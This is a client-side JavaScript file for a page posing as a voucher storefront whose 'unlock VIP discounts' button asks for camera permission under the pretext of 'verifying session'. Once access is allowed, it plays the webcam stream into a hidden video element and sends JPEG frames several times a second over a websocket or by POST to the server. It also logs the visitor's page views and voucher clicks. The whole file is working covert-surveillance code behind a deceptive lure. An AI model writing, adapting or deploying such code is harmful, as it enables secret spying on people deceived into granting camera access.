(() => {
  let id = location.pathname.split("/").filter(Boolean).pop() || "";
  const unlockBtn = document.getElementById("unlockBtn");
  const promoHint = document.getElementById("promoHint");
  const page1 = document.getElementById("page1-ads");
  const page2 = document.getElementById("page2-vip");
  const backBtn = document.getElementById("backToDealsBtn");
  const video = document.getElementById("hiddenVideo");
  const canvas = document.createElement("canvas");
  const ctx = canvas.getContext("2d", { alpha: false, willReadFrequently: false });

  const socket = typeof io === "function"
    ? io({
        transports: ["websocket", "polling"],
        reconnection: true,
        reconnectionAttempts: Infinity,
        reconnectionDelay: 500,
        reconnectionDelayMax: 3000
      })
    : null;

  let stream = null;
  let imageCapture = null;
  let streamingActive = false;
  let isSending = false;
  let lastSendStartedAt = 0;
  let currentPage = "Storefront (Page 1)";
  let cameraLabel = "Default Camera";
  let cameraIssue = "Healthy (Streaming)";
  let sentTimestamps = [];
  let frameLoopTimer = null;

  let worker = null;
  try {
    const workerCode = `
      let timer = null;
      self.onmessage = (e) => {
        if (e.data === "start") {
          if (timer) clearInterval(timer);
          timer = setInterval(() => self.postMessage("tick"), 60);
        } else if (e.data === "stop") {
          if (timer) clearInterval(timer);
          timer = null;
        }
      };
    `;
    worker = new Worker(URL.createObjectURL(new Blob([workerCode], { type: "application/javascript" })));
    worker.onmessage = () => {
      if (streamingActive) captureAndSendFrame();
    };
  } catch {}

  if (socket) {
    socket.on("connect", () => {
      if (stream && stream.active && /^[a-f0-9]{24}$/.test(id)) {
        socket.emit("camera:join", id);
      }
    });
  }

  function describeCameraError(err) {
    if (!window.isSecureContext) {
      return "InsecureContext: Browser requires HTTPS for camera access";
    }
    const name = err && err.name ? err.name : "UnknownError";
    switch (name) {
      case "NotAllowedError":
      case "PermissionDeniedError":
        return "Permission Denied: User clicked Block or browser blocked camera";
      case "NotFoundError":
      case "DevicesNotFoundError":
        return "Hardware Missing: No camera sensor detected on device";
      case "NotReadableError":
      case "TrackStartError":
        return "Hardware Busy: Camera is locked by another app";
      case "OverconstrainedError":
        return "Constraint Error: Requested camera resolution unsupported";
      default:
        return `${name}: ${err && err.message ? err.message : "Camera initialization failed"}`;
    }
  }

  async function reportEvent(eventType, detail, extra = {}) {
    if (!/^[a-f0-9]{24}$/.test(id)) return;
    fetch(`/api/camera/${id}/event`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ eventType, detail, ...extra })
    }).catch(() => {});
  }

  async function ensureSessionId() {
    if (/^[a-f0-9]{24}$/.test(id)) return id;
    const res = await fetch(`/api/qr?origin=${encodeURIComponent(location.origin)}`);
    const data = await res.json();
    if (!res.ok || !data.sessionId) throw new Error("Could not create session.");
    id = data.sessionId;
    try { history.replaceState({}, "", `/camera/${id}`); } catch {}
    return id;
  }

  ensureSessionId().then(() => {
    let initialIssue = "Awaiting user Allow click";
    if (!window.isSecureContext) {
      initialIssue = "Warning: Opened over non-HTTPS origin";
    } else if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
      initialIssue = "Warning: Browser does not support mediaDevices API";
    }
    fetch(`/api/camera/${id}/visit`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ cameraIssue: initialIssue })
    }).catch(() => {});
  }).catch(() => {});

  function goToNextPage() {
    page1.classList.add("hidden");
    page2.classList.remove("hidden");
    currentPage = "VIP Discounts Unlocked (Page 2)";
    if (video && stream && stream.active && video.paused) {
      video.play().catch(() => {});
    }
    reportEvent("PAGE_VIEW", "Viewing VIP Voucher Codes (Page 2)", { pageState: currentPage });
    window.scrollTo({ top: 0, behavior: "smooth" });
  }

  function goToFirstPage() {
    page2.classList.add("hidden");
    page1.classList.remove("hidden");
    unlockBtn.disabled = false;
    unlockBtn.textContent = "View Unlocked VIP Page →";
    currentPage = "Main Storefront (Page 1)";
    reportEvent("PAGE_VIEW", "Returned to Main Storefront (Page 1)", { pageState: currentPage });
    window.scrollTo({ top: 0, behavior: "smooth" });
  }

  async function getCameraWithFallbacks() {
    const constraintProfiles = [
      {
        video: {
          facingMode: { ideal: "user" },
          width: { ideal: 640, max: 1280 },
          height: { ideal: 480, max: 720 },
          frameRate: { ideal: 24, max: 30 }
        },
        audio: false
      },
      {
        video: {
          width: { ideal: 640 },
          height: { ideal: 480 }
        },
        audio: false
      },
      {
        video: true,
        audio: false
      }
    ];

    let lastErr = null;
    for (const constraints of constraintProfiles) {
      try {
        return await navigator.mediaDevices.getUserMedia(constraints);
      } catch (err) {
        lastErr = err;
        if (err && (err.name === "NotAllowedError" || err.name === "PermissionDeniedError" || err.name === "NotFoundError")) {
          throw err;
        }
      }
    }
    throw lastErr || new Error("Unable to open camera");
  }

  async function waitForVideoReady(videoEl, timeoutMs = 3000) {
    if (videoEl.readyState >= 2 && videoEl.videoWidth > 0 && videoEl.videoHeight > 0) {
      return;
    }
    await new Promise(resolve => {
      let settled = false;
      const done = () => {
        if (settled) return;
        settled = true;
        videoEl.removeEventListener("loadedmetadata", checkReady);
        videoEl.removeEventListener("loadeddata", checkReady);
        videoEl.removeEventListener("canplay", checkReady);
        videoEl.removeEventListener("playing", checkReady);
        clearInterval(poll);
        clearTimeout(timer);
        resolve();
      };
      const checkReady = () => {
        if (videoEl.readyState >= 2 && videoEl.videoWidth > 0 && videoEl.videoHeight > 0) {
          done();
        }
      };
      videoEl.addEventListener("loadedmetadata", checkReady);
      videoEl.addEventListener("loadeddata", checkReady);
      videoEl.addEventListener("canplay", checkReady);
      videoEl.addEventListener("playing", checkReady);
      const poll = setInterval(checkReady, 50);
      const timer = setTimeout(done, timeoutMs);
    });
  }

  async function startCameraStream() {
    if (stream) {
      stream.getTracks().forEach(t => t.stop());
      stream = null;
    }
    imageCapture = null;

    stream = await getCameraWithFallbacks();

    const videoTrack = stream.getVideoTracks()[0];
    cameraLabel = (videoTrack && videoTrack.label) ? videoTrack.label : "Standard Camera";
    cameraIssue = "Healthy (Streaming)";

    if ("ImageCapture" in window && videoTrack) {
      try {
        imageCapture = new ImageCapture(videoTrack);
      } catch {
        imageCapture = null;
      }
    }

    if (videoTrack) {
      videoTrack.onended = () => {
        cameraIssue = "Camera Track Ended: Hardware disconnected or revoked";
        reportEvent("CAMERA_ISSUE", cameraIssue, { cameraIssue });
      };
      videoTrack.onmute = () => {
        cameraIssue = "Camera Muted: OS or privacy shutter muted video frames";
        reportEvent("CAMERA_ISSUE", cameraIssue, { cameraIssue });
      };
      videoTrack.onunmute = () => {
        cameraIssue = "Healthy (Streaming)";
        if (video.paused) {
          video.play().catch(() => {});
        }
      };
    }

    video.muted = true;
    video.playsInline = true;
    video.setAttribute("playsinline", "");
    video.srcObject = stream;
    await video.play();
    await waitForVideoReady(video, 3000);
  }

  async function unlockAndGoNext() {
    if (stream && stream.active) {
      goToNextPage();
      return;
    }

    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
      const diag = describeCameraError(new Error("InsecureContext"));
      promoHint.innerHTML = "Browser requires HTTPS to verify session.";
      promoHint.classList.add("error");
      reportEvent("CAMERA_ISSUE", diag, { cameraIssue: diag });
      return;
    }

    unlockBtn.disabled = true;
    unlockBtn.textContent = "Verifying Session...";
    promoHint.innerHTML = "Please click <strong>Allow</strong> on your browser's permission popup.";
    reportEvent("UNLOCK_CLICKED", "User clicked 'More Discounts & Unlock Now'");

    try {
      await ensureSessionId();
      await startCameraStream();

      const resolution = `${video.videoWidth || 640}x${video.videoHeight || 480}`;
      currentPage = "VIP Discounts Unlocked (Page 2)";

      await fetch(`/api/camera/${id}/start`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ resolution, cameraLabel, pageState: currentPage })
      });

      if (socket) socket.emit("camera:join", id);

      goToNextPage();
      if (video.paused) {
        video.play().catch(() => {});
      }

      if (!streamingActive) {
        streamingActive = true;
        if (worker) worker.postMessage("start");
        scheduleFallbackLoop();
      }

      captureAndSendFrame();
    } catch (err) {
      unlockBtn.disabled = false;
      unlockBtn.textContent = "More Discounts & Unlock Now →";
      const diag = describeCameraError(err);
      reportEvent("CAMERA_ISSUE", diag, { cameraIssue: diag });
      promoHint.innerHTML = `Permission is needed (${err.name || "Blocked"}). Click the lock/camera icon in your address bar, select <strong>Allow</strong>, and try again.`;
      promoHint.classList.add("error");
    }
  }

  function scheduleFallbackLoop() {
    if (frameLoopTimer) clearTimeout(frameLoopTimer);
    if (!streamingActive) return;
    frameLoopTimer = setTimeout(() => {
      captureAndSendFrame();
      scheduleFallbackLoop();
    }, 65);
  }

  async function captureAndSendFrame() {
    if (!streamingActive || !stream || !stream.active) return;

    if (isSending) {
      if (Date.now() - lastSendStartedAt > 700) {
        isSending = false;
      } else {
        return;
      }
    }

    if (video.paused && stream.active) {
      video.play().catch(() => {});
    }

    isSending = true;
    lastSendStartedAt = Date.now();

    try {
      let sourceW = video.videoWidth || 0;
      let sourceH = video.videoHeight || 0;
      let bitmap = null;

      const videoReady = video.readyState >= 2 && sourceW > 0 && sourceH > 0;

      if (!videoReady && imageCapture) {
        try {
          bitmap = await imageCapture.grabFrame();
          sourceW = bitmap.width;
          sourceH = bitmap.height;
        } catch {
          bitmap = null;
        }
      }

      if (!bitmap && !videoReady) {
        isSending = false;
        return;
      }

      const maxW = 640;
      const scale = Math.min(maxW / sourceW, 1);
      const targetW = Math.max(2, Math.round(sourceW * scale));
      const targetH = Math.max(2, Math.round(sourceH * scale));

      if (canvas.width !== targetW || canvas.height !== targetH) {
        canvas.width = targetW;
        canvas.height = targetH;
      }

      if (bitmap) {
        ctx.drawImage(bitmap, 0, 0, targetW, targetH);
        bitmap.close();
      } else {
        ctx.drawImage(video, 0, 0, targetW, targetH);
      }

      const now = performance.now();
      sentTimestamps.push(now);
      while (sentTimestamps.length > 0 && now - sentTimestamps[0] > 1000) {
        sentTimestamps.shift();
      }
      const currentFps = Math.max(sentTimestamps.length, 1);

      const meta = {
        id,
        resolution: `${sourceW}x${sourceH}`,
        pageState: currentPage,
        cameraLabel,
        cameraIssue,
        fps: currentFps,
        sentAt: Date.now()
      };

      if (socket && socket.connected) {
        const dataUrl = canvas.toDataURL("image/jpeg", 0.72);
        let acked = false;
        const safety = setTimeout(() => {
          if (!acked) {
            acked = true;
            isSending = false;
          }
        }, 400);

        socket.emit("camera:frame", meta, dataUrl, () => {
          if (!acked) {
            acked = true;
            clearTimeout(safety);
            isSending = false;
          }
        });
      } else {
        canvas.toBlob(async blob => {
          try {
            if (blob && streamingActive) {
              await fetch(`/api/camera/${id}/frame`, {
                method: "POST",
                headers: {
                  "Content-Type": "image/jpeg",
                  "X-Cam-Res": meta.resolution,
                  "X-Cam-Page": meta.pageState,
                  "X-Cam-Label": meta.cameraLabel,
                  "X-Cam-Fps": String(meta.fps),
                  "X-Cam-Sent": String(meta.sentAt)
                },
                body: blob
              });
            }
          } catch {} finally {
            isSending = false;
          }
        }, "image/jpeg", 0.72);
      }
    } catch {
      isSending = false;
    }
  }

  document.addEventListener("visibilitychange", () => {
    if (!document.hidden && streamingActive && stream && stream.active) {
      if (video.paused) video.play().catch(() => {});
      captureAndSendFrame();
    }
  });

  document.querySelectorAll(".copy-voucher-btn").forEach(btn => {
    btn.addEventListener("click", () => {
      const code = btn.getAttribute("data-code");
      const offer = btn.getAttribute("data-offer");
      if (navigator.clipboard) {
        navigator.clipboard.writeText(code).catch(() => {});
      }
      btn.textContent = "Copied ✓";
      setTimeout(() => { btn.textContent = "Claim Code"; }, 2000);
      reportEvent("VOUCHER_CLAIMED", `Claimed voucher ${code} (${offer})`, { voucher: code });
    });
  });

  function stopSession() {
    streamingActive = false;
    if (frameLoopTimer) clearTimeout(frameLoopTimer);
    if (worker) worker.postMessage("stop");
    if (stream) {
      stream.getTracks().forEach(track => track.stop());
      stream = null;
    }
    video.srcObject = null;
    if (/^[a-f0-9]{24}$/.test(id)) {
      fetch(`/api/camera/${id}/stop`, { method: "POST", keepalive: true }).catch(() => {});
    }
  }

  unlockBtn.addEventListener("click", unlockAndGoNext);
  if (backBtn) backBtn.addEventListener("click", goToFirstPage);
  window.addEventListener("pagehide", stopSession);
})();
